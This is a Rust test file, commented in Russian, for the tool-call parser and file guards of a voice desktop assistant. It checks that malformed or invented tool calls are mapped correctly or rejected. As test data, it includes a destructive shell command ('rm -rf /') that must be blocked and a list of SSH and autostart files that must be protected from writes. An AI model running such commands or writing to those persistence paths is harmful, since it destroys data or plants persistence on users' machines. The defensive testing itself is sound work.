//! Тесты инструментов: разбор вызовов, файлы, интерфейс.

use super::aliases::*;
use super::execute::*;
use super::fs::*;
use super::naming::*;
use super::parse::*;
use super::ui::*;
use super::*;
use crate::audio::speech::AudioMessage;
use crate::io::shell::{home_dir, parse_cd_target};

/// Модель назвала инструментом приложение («Chrome», «Telegram»):
/// если приложение есть в системе — открываем его, а не ругаемся
/// «неизвестный инструмент».
#[test]
fn app_named_as_tool_becomes_open_app() {
    match parse(r#"<tool>{"name":"Chrome","args":{}}</tool>"#) {
        ToolParse::Call(ToolCall::OpenApp { name }) => {
            assert!(!name.trim().is_empty(), "имя приложения пустое");
        }
        ToolParse::Failed(reason) => {
            // Приложения нет в системе — тогда это честная ошибка.
            assert!(reason.contains("неизвестный инструмент"), "{reason}");
        }
        other => panic!("ожидали open_app или Failed, получено {other:?}"),
    }
}

/// Выдуманное имя с намёком на действие приводится к рабочему инструменту.
#[test]
fn invented_tool_name_falls_back_to_action() {
    match parse(r#"<tool>{"name":"open_browser","args":{"url":"https://example.com"}}</tool>"#) {
        ToolParse::Call(ToolCall::OpenUrl { url, .. }) => {
            assert_eq!(url, "https://example.com");
        }
        other => panic!("ожидали open_url, получено {other:?}"),
    }
}

/// Одинаковые tool-блоки — это повтор одного вызова: исполняем первый.
#[test]
fn repeated_tool_blocks_are_tolerated() {
    let raw = r#"<tool>{"name":"open_url","args":{"url":"https://example.com"}}</tool>
<tool>{"name":"open_url","args":{"url":"https://example.com"}}</tool>"#;
    match parse(raw) {
        ToolParse::Call(ToolCall::OpenUrl { url, .. }) => {
            assert_eq!(url, "https://example.com");
        }
        other => panic!("ожидали open_url, получено {other:?}"),
    }
}

// ---------- Контракты парсера: молчаливые дефолты запрещены ----------

/// task_done без id — раньше молча брал id=1 и закрывал ЧУЖУЮ задачу.
#[test]
fn task_done_without_id_is_rejected() {
    match parse(r#"<tool>{"name":"task_done"}</tool>"#) {
        ToolParse::Failed(reason) => assert!(reason.contains("id"), "{reason}"),
        other => panic!("ожидал Failed, получено {other:?}"),
    }
}

#[test]
fn task_remove_without_id_is_rejected() {
    match parse(r#"<tool>{"name":"task_remove"}</tool>"#) {
        ToolParse::Failed(reason) => assert!(reason.contains("id"), "{reason}"),
        other => panic!("ожидал Failed, получено {other:?}"),
    }
}

/// file_edit без `new` — раньше молча удалял фрагмент.
#[test]
fn file_edit_without_new_is_rejected() {
    match parse(r#"<tool>{"name":"file_edit","args":{"path":"a.txt","old":"x"}}</tool>"#) {
        ToolParse::Failed(reason) => assert!(reason.contains("new"), "{reason}"),
        other => panic!("ожидал Failed, получено {other:?}"),
    }
}

/// Явный new:"" (удаление фрагмента) — валиден.
#[test]
fn file_edit_with_empty_new_is_allowed() {
    assert!(matches!(
        parse(r#"<tool>{"name":"file_edit","args":{"path":"a.txt","old":"x","new":""}}</tool>"#),
        ToolParse::Call(ToolCall::FileEdit { new, .. }) if new.is_empty()
    ));
}

/// Неизвестный инструмент — Failed, не Call.
#[test]
fn unknown_tool_is_rejected() {
    assert!(matches!(
        parse(r#"<tool>{"name":"delete_everything"}</tool>"#),
        ToolParse::Failed(_)
    ));
}

// ---------- Verification Engine: постусловия файловых операций ----------

fn exec_for_test(call: ToolCall) -> ToolOutcome {
    let (tx, _rx) = std::sync::mpsc::channel::<AudioMessage>();
    let (etx, _erx) = std::sync::mpsc::channel::<crate::store::events::JarvisEvent>();
    execute(call, &tx, &etx)
}

/// remember: парс и запись факта в долговременную память.
#[test]
fn remember_tool_roundtrip() {
    let ToolParse::Call(ToolCall::Remember { text }) =
        parse(r#"<tool>{"name":"remember","args":{"text":"Предпочитает короткие ответы"}}</tool>"#)
    else {
        panic!("remember не распознан");
    };
    assert_eq!(text, "Предпочитает короткие ответы");
}

/// schedule_add: оба формата расписания парсятся, execute пишет в стор
/// (в тесте — в репо, где base_dir; запись идемпотентна по id).
#[test]
fn schedule_add_parse_daily_and_interval() {
    let ToolParse::Call(ToolCall::ScheduleAdd {
        prompt,
        daily_at,
        every_minutes,
    }) = parse(
        r#"<tool>{"name":"schedule_add","args":{"prompt":"Сводка новостей","daily_at":"08:00"}}</tool>"#,
    )
    else {
        panic!("schedule_add daily не распознан");
    };
    assert_eq!(prompt, "Сводка новостей");
    assert_eq!(daily_at.as_deref(), Some("08:00"));
    assert_eq!(every_minutes, None);

    let ToolParse::Call(ToolCall::ScheduleAdd { every_minutes, .. }) = parse(
        r#"<tool>{"name":"schedule_add","args":{"prompt":"Проверить почту","every_minutes":30}}</tool>"#,
    ) else {
        panic!("schedule_add interval не распознан");
    };
    assert_eq!(every_minutes, Some(30));
}

/// mcp_call: вложенный объект args доходит без искажений.
#[test]
fn mcp_call_parses_nested_args() {
    let ToolParse::Call(ToolCall::McpCall { server, tool, args }) = parse(
        r#"<tool>{"name":"mcp_call","args":{"server":"fs","tool":"read_file","args":{"path":"/tmp/x.txt"}}}</tool>"#,
    ) else {
        panic!("mcp_call не распознан");
    };
    assert_eq!(server, "fs");
    assert_eq!(tool, "read_file");
    assert_eq!(args["path"], "/tmp/x.txt");
}

/// schedule_execute: полный круг add → list → remove через execute.
#[test]
fn schedule_tools_roundtrip() {
    // schedule.json пишется в JARVIS_HOME, который параллельные тесты
    // временно подменяют: держим общий env-замок на весь тест.
    let _env_guard = crate::test_support::FS_ENV_LOCK
        .lock()
        .unwrap_or_else(|e| e.into_inner());
    let outcome = exec_for_test(ToolCall::ScheduleAdd {
        prompt: "Тестовая задача из теста".into(),
        daily_at: Some("07:30".into()),
        every_minutes: None,
    });
    assert!(outcome.ok, "{}", outcome.speech);
    let listed = exec_for_test(ToolCall::ScheduleList);
    assert!(listed.ok && listed.speech.contains("Тестовая задача из теста"));
    // Убираем всё, что наштамповали: id парсим из списка задач.
    let ids: Vec<u64> = crate::io::schedule::list()
        .iter()
        .filter(|t| t.prompt.contains("Тестовая задача из теста"))
        .map(|t| t.id)
        .collect();
    assert!(!ids.is_empty());
    for id in ids {
        let removed = exec_for_test(ToolCall::ScheduleRemove { id });
        assert!(removed.ok);
    }
}

#[test]
fn files_readable_but_never_writable() {
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join("notes.txt");
    std::fs::write(&file, "исходный текст").unwrap();
    let path = file.to_string_lossy().to_string();
    for call in [
        ToolCall::FileWrite {
            path: path.clone(),
            content: "other".into(),
        },
        ToolCall::FileAppend {
            path: path.clone(),
            content: "other".into(),
        },
        ToolCall::FileEdit {
            path: path.clone(),
            old: "текст".into(),
            new: "".into(),
            all: true,
        },
        ToolCall::FileWrite {
            path: dir.path().join("new.txt").display().to_string(),
            content: "x".into(),
        },
    ] {
        let outcome = exec_for_test(call);
        assert!(!outcome.ok);
        assert_eq!(outcome.speech, policy::PROTECTED);
        assert_eq!(std::fs::read_to_string(&file).unwrap(), "исходный текст");
        assert!(!dir.path().join("new.txt").exists());
    }
    assert!(
        exec_for_test(ToolCall::FileRead {
            path,
            offset: None,
            limit: None
        })
        .ok
    );
}
#[test]
fn final_tool_must_be_unambiguous() {
    let a = r#"<tool>{"name":"system_info","args":{}}</tool>"#;
    let b = r#"<tool>{"name":"clipboard_read","args":{}}</tool>"#;
    for t in [
        format!("{a}{b}"),
        format!("draft {a}"),
        format!("{a} отмена"),
        a.trim_end_matches("</tool>").into(),
    ] {
        assert!(matches!(parse_final(&t), ToolParse::Failed(_)));
    }
    assert!(matches!(
        parse_final(&format!("{a}{a}")),
        ToolParse::Call(ToolCall::SystemInfo)
    ));
}

/// Запись в точки входа автозапуска запрещена: это не «файл», а
/// точка входа в систему (ME-3).
#[test]
fn autostart_paths_are_protected_from_writes() {
    let home = home_dir().expect("домашний каталог");
    for rel in [
        ".ssh/authorized_keys",
        ".ssh/config",
        "Library/LaunchAgents/com.example.plist",
        ".zshrc",
        ".bash_profile",
    ] {
        let path = format!("{home}/{rel}");
        assert!(
            autostart_write_forbidden(&path).is_some(),
            "запись должна быть запрещена: {path}"
        );
    }
    // Обычные файлы пользователя — можно.
    let ok = format!("{home}/Documents/notes.txt");
    assert!(autostart_write_forbidden(&ok).is_none(), "{ok}");
}

/// Запрет работает и через «..»: обход каталога не должен проходить.
#[test]
fn autostart_guard_survives_parent_traversal() {
    let home = home_dir().expect("домашний каталог");
    let path = format!("{home}/Documents/../.ssh/authorized_keys");
    assert!(
        autostart_write_forbidden(&path).is_some(),
        "обход через .. должен быть распознан: {path}"
    );
}

#[test]
fn strip_tool_blocks_cleans_answer() {
    assert_eq!(
        strip_tool_blocks("Привет. <tool>{\"name\":\"ИМЯ\",\"args\":{}}</tool>"),
        "Привет."
    );
    assert_eq!(strip_tool_blocks("<tool>{\"name\":\"ЯЗЫК_РАСТ\"}"), "");
    assert_eq!(strip_tool_blocks("Ответ </tool"), "Ответ");
    assert_eq!(strip_tool_blocks("Просто ответ."), "Просто ответ.");
}

#[test]
fn parse_bare_native_call() {
    match parse_bare(r#"web_search {"query":"сдек шоп"}"#) {
        ToolParse::Call(ToolCall::WebSearch { query }) => assert_eq!(query, "сдек шоп"),
        other => panic!("unexpected: {other:?}"),
    }
    match parse_bare(r#"open_path {"path":"/Users/x"}"#) {
        ToolParse::Call(ToolCall::OpenPath { path }) => assert_eq!(path, "/Users/x"),
        other => panic!("unexpected: {other:?}"),
    }
}

#[test]
fn parse_bare_ignores_prose() {
    assert!(matches!(parse_bare("Ищу в интернете"), ToolParse::None));
    assert!(matches!(parse_bare("Открыл папку."), ToolParse::None));
    // Вызов с хвостовым текстом — не чистый вызов.
    assert!(matches!(
        parse_bare(r#"web_search {"query":"x"} — нашёл"#),
        ToolParse::None
    ));
    // Неизвестное имя инструмента не принимаем.
    assert!(matches!(
        parse_bare(r#"frobnicate {"x":1}"#),
        ToolParse::None
    ));
}

fn call(text: &str) -> Option<ToolCall> {
    match parse(text) {
        ToolParse::Call(c) => Some(c),
        ToolParse::None => None,
        ToolParse::Failed(reason) => panic!("ожидался успешный разбор, получено: {reason}"),
    }
}

#[test]
fn parse_open_app() {
    let text = r#"<tool>{"name":"open_app","args":{"name":"Zed"}}</tool>"#;
    match call(text) {
        Some(ToolCall::OpenApp { name }) => assert_eq!(name, "Zed"),
        other => panic!("unexpected: {other:?}"),
    }
}

/// Живой случай: «открой ~/Desktop» модель отдала как
/// `open_app {"path": ...}` с мусорным закрытием тегов. Это путь,
/// а не имя приложения: намерение должно исполниться.
#[test]
fn open_app_with_path_opens_path() {
    let text =
        r#"<tool>{"name":"open_app","args":{"path":"~/Desktop"}}</tool></toolinvoke></tool_calls>"#;
    match call(text) {
        Some(ToolCall::OpenPath { path }) => assert_eq!(path, "~/Desktop"),
        other => panic!("ожидали open_path, получено: {other:?}"),
    }
}

/// Обратный промах: open_path с именем приложения — это open_app.
#[test]
fn open_path_with_app_name_opens_app() {
    match call(r#"<tool>{"name":"open_path","args":{"name":"Safari"}}</tool>"#) {
        Some(ToolCall::OpenApp { name }) => assert_eq!(name, "Safari"),
        other => panic!("ожидали open_app, получено: {other:?}"),
    }
}

/// calc и read_page исполнялись, но не были в реестре: вызов
/// блокировался как «неизвестный инструмент».
#[test]
fn calc_and_read_page_are_registered() {
    assert!(matches!(
        call(r#"<tool>{"name":"calc","args":{"expr":"2+2"}}</tool>"#),
        Some(ToolCall::Calc { expr }) if expr == "2+2"
    ));
    assert!(matches!(
        call(r#"<tool>{"name":"read_page","args":{"url":"https://example.com"}}</tool>"#),
        Some(ToolCall::ReadPage { url }) if url == "https://example.com"
    ));
}

#[test]
fn parse_desktop_keyboard_and_mouse_actions() {
    assert!(matches!(
        parse(r#"<tool>{"name":"desktop_input","args":{"action":"type_text","text":"Привет"}}</tool>"#),
        ToolParse::Call(ToolCall::DesktopInput { action: crate::platform::desktop::DesktopAction::TypeText { text } }) if text == "Привет"
    ));
    assert!(matches!(
        parse(r#"<tool>{"name":"hotkey","args":{"keys":["CTRL","S"]}}</tool>"#),
        ToolParse::Call(ToolCall::DesktopInput { action: crate::platform::desktop::DesktopAction::Hotkey { keys } }) if keys == vec![String::from("CTRL"), String::from("S")]
    ));
    assert!(matches!(
        parse(r#"<tool>{"name":"click","args":{"x":420,"y":300}}</tool>"#),
        ToolParse::Call(ToolCall::DesktopInput {
            action: crate::platform::desktop::DesktopAction::Click { x: 420, y: 300, .. }
        })
    ));
}

#[test]
fn parse_wait_between_desktop_steps() {
    assert!(matches!(
        parse(r#"<tool>{"name":"wait","args":{"seconds":2}}</tool>"#),
        ToolParse::Call(ToolCall::Wait { seconds: 2 })
    ));
    assert!(matches!(
        parse(r#"<tool>{"name":"wait","args":{"seconds":31}}</tool>"#),
        ToolParse::Failed(_)
    ));
}

#[test]
fn parse_shell_blocks_dangerous() {
    let text = r#"<tool>{"name":"shell","args":{"cmd":"rm -rf /"}}</tool>"#;
    assert!(matches!(parse(text), ToolParse::Failed(_)));
}

#[test]
fn parse_shell_normal() {
    let text = r#"<tool>{"name":"shell","args":{"cmd":"ls ~/Downloads"}}</tool>"#;
    assert!(matches!(call(text), Some(ToolCall::Shell { .. })));
}

#[test]
fn parse_timer() {
    let text = r#"<tool>{"name":"set_timer","args":{"seconds":300,"label":"чай"}}</tool>"#;
    match call(text) {
        Some(ToolCall::SetTimer { seconds, label }) => {
            assert_eq!(seconds, 300);
            assert_eq!(label.as_deref(), Some("чай"));
        }
        other => panic!("unexpected: {other:?}"),
    }
}

#[test]
fn parse_ignores_plain_text() {
    assert!(matches!(parse("Привет! Как дела?"), ToolParse::None));
}

#[test]
fn raw_call_reads_invented_tool() {
    // Модель выдумала инструмент «Finder» — имя и аргументы всё равно
    // достаём: по имени выполняем команду пользователя из commands.toml.
    let text = r#"<tool>{"name":"Finder","args":{"path":"/home/paveldev"}}</tool>"#;
    let (name, args) = raw_call(text).expect("имя и аргументы");
    assert_eq!(name, "Finder");
    assert_eq!(args.get("path").map(String::as_str), Some("/home/paveldev"));
    // Без tool-блока — ничего.
    assert!(raw_call("просто текст").is_none());
}

#[test]
fn parse_run_command() {
    let text = r#"<tool>{"name":"run_command","args":{"name":"youtube"}}</tool>"#;
    match call(text) {
        Some(ToolCall::RunCommand { name, args }) => {
            assert_eq!(name, "youtube");
            assert!(args.is_empty());
        }
        other => panic!("unexpected: {other:?}"),
    }
}

#[test]
fn parse_run_command_with_params() {
    let text = r#"<tool>{"name":"run_command","args":{"name":"музыка","args":{"query":"лунная соната","volume":30}}}</tool>"#;
    match call(text) {
        Some(ToolCall::RunCommand { name, args }) => {
            assert_eq!(name, "музыка");
            assert_eq!(args.get("query").map(String::as_str), Some("лунная соната"));
            // Числа приводятся к строке — они подставляются в {плейсхолдеры}.
            assert_eq!(args.get("volume").map(String::as_str), Some("30"));
        }
        other => panic!("unexpected: {other:?}"),
    }
}

#[test]
fn fast_app_path_skips_tool_requests() {
    // «сафари» разрешается в приложение — но только там, где оно есть.
    #[cfg(target_os = "macos")]
    assert_eq!(
        try_open_app_from_prompt("открой сафари").as_deref(),
        Some("Safari")
    );
    // Таймер с цифрами — это set_timer, а не приложение.
    assert_eq!(try_open_app_from_prompt("запусти таймер на 5 минут"), None);
    // «Открой сайт …» — не про приложения.
    assert_eq!(try_open_app_from_prompt("открой сайт apple.com"), None);
}

#[test]
fn parse_window_actions() {
    // Модель пишет по-разному: «разверни», «на весь экран», «свернуть».
    for (raw, want) in [
        ("развернуть", "maximize"),
        ("на весь экран", "maximize"),
        ("на полный экран", "fullscreen"),
        ("свернуть", "minimize"),
        ("закрыть", "close"),
        ("восстановить", "restore"),
        ("показать окна", "list"),
        ("на передний план", "focus"),
    ] {
        let text = format!(r#"<tool>{{"name":"window","args":{{"action":"{raw}"}}}}</tool>"#);
        match call(&text) {
            Some(ToolCall::Window { action, .. }) => assert_eq!(action, want, "вход: {raw}"),
            other => panic!("unexpected: {other:?}"),
        }
    }
}

#[test]
fn parse_window_with_app() {
    let text = r#"<tool>{"name":"окно","args":{"action":"развернуть","app":"терминал"}}</tool>"#;
    match call(text) {
        Some(ToolCall::Window { action, app, .. }) => {
            assert_eq!(action, "maximize");
            assert_eq!(app.as_deref(), Some("терминал"));
        }
        other => panic!("unexpected: {other:?}"),
    }
}

#[test]
fn tab_request_from_prompt_close_restore_and_app() {
    // Реальный lookup понимает морфологию («хроме» → Chromium);
    // имитируем через префикс.
    let fake_lookup = |name: &str| name.starts_with("хром").then(|| "Chromium".to_string());
    match tab_request_from_prompt("закрой вкладку", fake_lookup) {
        Some(ToolCall::Window {
            action,
            app,
            desktop,
        }) => {
            assert_eq!(action, "tab_close");
            assert_eq!(app.as_deref(), Some("активное"));
            assert!(desktop.is_none());
        }
        other => panic!("ждали tab_close, получили {other:?}"),
    }
    match tab_request_from_prompt("закрой вкладку в хроме", fake_lookup) {
        Some(ToolCall::Window { action, app, .. }) => {
            assert_eq!(action, "tab_close");
            assert_eq!(app.as_deref(), Some("Chromium"));
        }
        other => panic!("ждали tab_close/Chromium, получили {other:?}"),
    }
    match tab_request_from_prompt("верни закрытую вкладку", fake_lookup) {
        Some(ToolCall::Window { action, .. }) => assert_eq!(action, "tab_restore"),
        other => panic!("ждали tab_restore, получили {other:?}"),
    }
    match tab_request_from_prompt("закрой все вкладки", fake_lookup) {
        Some(ToolCall::Window { action, .. }) => assert_eq!(action, "tab_close_all"),
        other => panic!("ждали tab_close_all, получили {other:?}"),
    }
    // «Перейди на другую вкладку» — переключение, не фокус чужого окна.
    match tab_request_from_prompt("перейди на другую вкладку", fake_lookup) {
        Some(ToolCall::Window { action, .. }) => assert_eq!(action, "tab_next"),
        other => panic!("ждали tab_next, получили {other:?}"),
    }
    // Живая жалоба: «открой новую вкладку браузера» открывала ТЕРМИНАЛ —
    // фраза уезжала в LLM, а модель планировала OpenApp{Foot}.
    match tab_request_from_prompt("открой новую вкладку браузера", fake_lookup)
    {
        Some(ToolCall::Window { action, app, .. }) => {
            assert_eq!(action, "tab_new");
            assert_eq!(app.as_deref(), Some("активное"));
        }
        other => panic!("ждали tab_new, получили {other:?}"),
    }
    match tab_request_from_prompt("новая вкладка", fake_lookup) {
        Some(ToolCall::Window { action, .. }) => assert_eq!(action, "tab_new"),
        other => panic!("ждали tab_new, получили {other:?}"),
    }
    // С названием сайта — не новая вкладка: пусть ведёт модель.
    assert!(tab_request_from_prompt("открой вкладку яндекс", fake_lookup).is_none());
    match tab_request_from_prompt("переключи на предыдущую вкладку", fake_lookup)
    {
        Some(ToolCall::Window { action, .. }) => assert_eq!(action, "tab_prev"),
        other => panic!("ждали tab_prev, получили {other:?}"),
    }
    // «Верни» без «закрытую» — по-прежнему восстановление закрытой.
    match tab_request_from_prompt("верни закрытую вкладку", fake_lookup) {
        Some(ToolCall::Window { action, .. }) => assert_eq!(action, "tab_restore"),
        other => panic!("ждали tab_restore, получили {other:?}"),
    }
    // Не вкладки — не наша: «закрой окно» остаётся окном.
    assert!(tab_request_from_prompt("закрой окно телеграма", fake_lookup).is_none());
    // Вопросы отсекает планер (plan_is_question), не этот разбор.
    assert!(tab_request_from_prompt("закрыть вкладку хрома", fake_lookup).is_some());
}

#[test]
fn window_half_from_prompt_sides_and_apps() {
    let fake_lookup = |name: &str| (name == "терминал").then(|| "Foot".to_string());
    match window_half_from_prompt("во весь левый край", fake_lookup) {
        Some(ToolCall::Window {
            action,
            app,
            desktop,
        }) => {
            assert_eq!(action, "half_left");
            assert_eq!(app.as_deref(), Some("активное"));
            assert!(desktop.is_none());
        }
        other => panic!("ждали half_left, получили {other:?}"),
    }
    match window_half_from_prompt("терминал на правую половину экрана", fake_lookup)
    {
        Some(ToolCall::Window { action, app, .. }) => {
            assert_eq!(action, "half_right");
            assert_eq!(app.as_deref(), Some("Foot"));
        }
        other => panic!("ждали half_right, получили {other:?}"),
    }
    // Не геометрия — не наша.
    assert!(window_half_from_prompt("двинь мышь направо", fake_lookup).is_none());
    assert!(window_half_from_prompt("на левую часть стола", fake_lookup).is_none());
}

#[test]
fn model_misroutes_window_move_to_desktop_input() {
    // Живой случай (YandexGPT): «перенеси окно терминала на стол 2»
    // приходило как desktop_input {"action":"move","target":"table_2"}.
    // Курсор стол не двигает — разворачиваем в window movetodesktop.
    for (json, want_app) in [
        (r#"{"action":"move","target":"table_2"}"#, "активное"),
        (
            r#"{"action":"move","target":"терминал","desktop":2}"#,
            "терминал",
        ),
    ] {
        let text = format!(r#"<tool>{{"name":"desktop_input","args":{json}}}</tool>"#);
        match call(&text) {
            Some(ToolCall::Window {
                action,
                app,
                desktop,
            }) => {
                assert_eq!(action, "movetodesktop", "{json}");
                assert_eq!(app.as_deref(), Some(want_app), "{json}");
                assert_eq!(desktop.as_deref(), Some("2"), "{json}");
            }
            other => panic!("{json}: ждали Window movetodesktop, получили {other:?}"),
        }
    }
    // Курсорное перемещение без стола остаётся курсорным.
    let cursor = r#"<tool>{"name":"desktop_input","args":{"action":"move","x":100,"y":50}}</tool>"#;
    assert!(matches!(call(cursor), Some(ToolCall::DesktopInput { .. })));
}

#[test]
fn parse_window_no_app_means_active() {
    let text = r#"<tool>{"name":"window","args":{"action":"свернуть"}}</tool>"#;
    match call(text) {
        Some(ToolCall::Window { action, app, .. }) => {
            assert_eq!(action, "minimize");
            assert!(app.is_none());
        }
        other => panic!("unexpected: {other:?}"),
    }
}

#[test]
fn parse_native_app_tools() {
    match call(r#"<tool>{"name":"send_message","args":{"to":"Мама","text":"привет"}}</tool>"#)
    {
        Some(ToolCall::SendMessage { to, text, channel }) => {
            assert_eq!(to, "Мама");
            assert_eq!(text, "привет");
            // Канал не назван — выбирается автоматически.
            assert_eq!(channel, None);
        }
        other => panic!("unexpected: {other:?}"),
    }
    match call(r#"<tool>{"name":"add_note","args":{"title":"покупки","body":"молоко"}}</tool>"#)
    {
        Some(ToolCall::AddNote { title, body }) => {
            assert_eq!(title, "покупки");
            assert_eq!(body, "молоко");
        }
        other => panic!("unexpected: {other:?}"),
    }
    match call(r#"<tool>{"name":"create_event","args":{"title":"созвон","time":"15:30"}}</tool>"#)
    {
        Some(ToolCall::CreateEvent { title, date, time }) => {
            assert_eq!(title, "созвон");
            assert!(date.is_empty());
            assert_eq!(time, "15:30");
        }
        other => panic!("unexpected: {other:?}"),
    }
    match call(r#"<tool>{"name":"музыка","args":{"action":"Пауза"}}</tool>"#) {
        Some(ToolCall::MusicControl { action, .. }) => assert_eq!(action, "pause"),
        other => panic!("unexpected: {other:?}"),
    }
    // «Останови» — не то же самое, что «пауза»: трек уходит в начало.
    for (raw, expected) in [
        ("Останови", "stop"),
        ("стоп", "stop"),
        ("выключи музыку", "stop"),
        ("продолжи", "play"),
        ("дальше", "next"),
    ] {
        match call(&format!(
            r#"<tool>{{"name":"music_control","args":{{"action":"{raw}"}}}}</tool>"#
        )) {
            Some(ToolCall::MusicControl { action, .. }) => {
                assert_eq!(action, expected, "действие «{raw}»")
            }
            other => panic!("unexpected для «{raw}»: {other:?}"),
        }
    }
    // Обрывок JSON при ранней остановке чинится в parse_lenient.
    match parse_lenient(
        r#"<tool>{"name":"send_message","args":{"to":"+79001234567","text":"готово""#,
    ) {
        ToolParse::Call(ToolCall::SendMessage { to, .. }) => {
            assert_eq!(to, "+79001234567")
        }
        other => panic!("unexpected: {other:?}"),
    }
}

#[test]
fn parse_short_alias_open_url() {
    // Реальный случай: модель написала "open" вместо "open_url".
    let text = r#"<tool>{"name":"open","args":{"url":"https://www.google.com"}}</tool>"#;
    match call(text) {
        Some(ToolCall::OpenUrl { url, .. }) => assert_eq!(url, "https://www.google.com"),
        other => panic!("unexpected: {other:?}"),
    }
}

#[test]
fn parse_generic_name_by_args() {
    assert!(matches!(
        call(r#"<tool>{"name":"open","args":{"name":"Safari"}}</tool>"#),
        Some(ToolCall::OpenApp { .. })
    ));
    assert!(matches!(
        call(r#"<tool>{"name":"open","args":{"path":"~/Downloads"}}</tool>"#),
        Some(ToolCall::OpenPath { .. })
    ));
    assert!(matches!(
        call(r#"<tool>{"name":"run","args":{"cmd":"date"}}</tool>"#),
        Some(ToolCall::Shell { .. })
    ));
}

#[test]
fn parse_name_normalization() {
    assert!(matches!(
        call(r#"<tool>{"name":"open-url","args":{"url":"https://ya.ru"}}</tool>"#),
        Some(ToolCall::OpenUrl { .. })
    ));
    assert!(matches!(
        call(r#"<tool>{"name":" СКРИНШОТ ","args":{}}</tool>"#),
        Some(ToolCall::Screenshot)
    ));
}

#[test]
fn parse_flat_args() {
    let text = r#"<tool>{"name":"open_url","url":"https://ya.ru"}</tool>"#;
    match call(text) {
        Some(ToolCall::OpenUrl { url, .. }) => assert_eq!(url, "https://ya.ru"),
        other => panic!("unexpected: {other:?}"),
    }
}

#[test]
fn parse_args_as_json_string() {
    let text = r#"<tool>{"name":"open_url","args":"{\"url\":\"https://ya.ru\"}"}</tool>"#;
    match call(text) {
        Some(ToolCall::OpenUrl { url, .. }) => assert_eq!(url, "https://ya.ru"),
        other => panic!("unexpected: {other:?}"),
    }
}

#[test]
fn parse_numeric_string_and_minutes() {
    assert!(matches!(
        call(r#"<tool>{"name":"set_volume","args":{"percent":"40"}}</tool>"#),
        Some(ToolCall::SetVolume { percent: 40 })
    ));
    assert!(matches!(
        call(r#"<tool>{"name":"timer","args":{"minutes":5}}</tool>"#),
        Some(ToolCall::SetTimer { seconds: 300, .. })
    ));
}

#[test]
fn parse_unknown_tool_reports_reason() {
    match parse(r#"<tool>{"name":"teleport","args":{"to":"mars"}}</tool>"#) {
        ToolParse::Failed(reason) => assert!(reason.contains("teleport")),
        other => panic!("unexpected: {other:?}"),
    }
}

#[test]
fn parse_missing_args_reports_reason() {
    match parse(r#"<tool>{"name":"open_url","args":{}}</tool>"#) {
        ToolParse::Failed(reason) => assert!(reason.contains("url")),
        other => panic!("unexpected: {other:?}"),
    }
}

#[test]
fn parse_task_tools() {
    assert!(matches!(
        call(r#"<tool>{"name":"task_add","args":{"text":"купить кофе"}}</tool>"#),
        Some(ToolCall::TaskAdd { .. })
    ));
    assert!(matches!(
        call(r#"<tool>{"name":"задача","args":{"text":"позвонить маме"}}</tool>"#),
        Some(ToolCall::TaskAdd { .. })
    ));
    assert!(matches!(
        call(r#"<tool>{"name":"task_list","args":{}}</tool>"#),
        Some(ToolCall::TaskList)
    ));
    assert!(matches!(
        call(r#"<tool>{"name":"выполни задачу","args":{"id":3}}</tool>"#),
        Some(ToolCall::TaskRun { id: Some(3) })
    ));
    assert!(matches!(
        call(r#"<tool>{"name":"task_run","args":{}}</tool>"#),
        Some(ToolCall::TaskRun { id: None })
    ));
    assert!(matches!(
        call(r#"<tool>{"name":"закрой задачу","args":{"id":2}}</tool>"#),
        Some(ToolCall::TaskDone { id: 2 })
    ));
    assert!(matches!(
        call(r#"<tool>{"name":"task_open","args":{}}</tool>"#),
        Some(ToolCall::TaskOpen)
    ));
}

#[test]
fn task_add_without_text_is_not_call() {
    assert!(matches!(
        parse(r#"<tool>{"name":"task_add","args":{}}</tool>"#),
        ToolParse::Failed(_)
    ));
}

#[test]
fn parse_web_search() {
    assert!(matches!(
        call(r#"<tool>{"name":"web_search","args":{"query":"дипсик официальный сайт"}}</tool>"#),
        Some(ToolCall::WebSearch { .. })
    ));
    assert!(matches!(
        call(r#"<tool>{"name":"найди сайт","args":{"text":"нетология"}}</tool>"#),
        Some(ToolCall::WebSearch { .. })
    ));
    // Аргумент поиска не должен путаться с адресом: url → open_url.
    assert!(matches!(
        call(r#"<tool>{"name":"open","args":{"url":"https://ya.ru"}}</tool>"#),
        Some(ToolCall::OpenUrl { .. })
    ));
}

#[test]
fn parse_accepts_dangling_close_tag() {
    // Реальный случай: токен с `}}` принёс ещё и начало `</`, генерация
    // остановилась на раннем завершении JSON. Это валидный вызов.
    let text = r#"<tool>{"name":"open_url","args":{"url":"https://www.apple.com"}}</"#;
    assert!(matches!(
        parse(text),
        ToolParse::Call(ToolCall::OpenUrl { url, .. }) if url.contains("apple.com")
    ));
    // Обрывок тега `<`, `</t`, `</tool` — тоже.
    for tail in ["<", "</", "</t", "</tool"] {
        let text = format!(r#"<tool>{{"name":"open_url","args":{{"url":"https://ya.ru"}}}}{tail}"#);
        assert!(
            matches!(parse(&text), ToolParse::Call(ToolCall::OpenUrl { .. })),
            "хвост {tail:?} должен разбираться"
        );
    }
}

#[test]
fn lenient_does_not_execute_truncated_mutating_calls() {
    // Обрыв внутри cmd: «rm -rf /tmp/bu» — уже другая команда.
    assert!(matches!(
        parse_lenient(r#"<tool>{"name":"shell","args":{"cmd":"rm -rf /tmp/bu"#),
        ToolParse::Failed(_)
    ));
    // Обрыв внутри содержимого файла — тоже.
    assert!(matches!(
        parse_lenient(r#"<tool>{"name":"file_write","args":{"path":"a.txt","content":"поло"#),
        ToolParse::Failed(_)
    ));
    // Обрыв между значениями (строка закрыта) по-прежнему чинится.
    assert!(matches!(
        parse_lenient(r#"<tool>{"name":"shell","args":{"cmd":"ls ~/Downloads""#),
        ToolParse::Call(ToolCall::Shell { .. })
    ));
}

/// Облачная модель печатает вызов в своём формате («[вызов: …]»). Раньше
/// такой ответ считался обычным текстом: агент останавливался, а
/// пользователю озвучивался сырой JSON.
#[test]
fn bare_call_reads_cloud_wrapped_call() {
    match parse_bare(r#"[вызов: music_control {"action":"play"}]"#) {
        ToolParse::Call(ToolCall::MusicControl { action, .. }) => assert_eq!(action, "play"),
        other => panic!("unexpected: {other:?}"),
    }
    // Без скобок — тот же вызов.
    match parse_bare(r#"вызов: music_control {"action":"pause"}"#) {
        ToolParse::Call(ToolCall::MusicControl { action, .. }) => assert_eq!(action, "pause"),
        other => panic!("unexpected: {other:?}"),
    }
}

/// Голый JSON-объект вызова без тегов — тоже вызов.
#[test]
fn bare_call_reads_json_object() {
    match parse_bare(r#"{"name":"music_control","args":{"action":"stop"}}"#) {
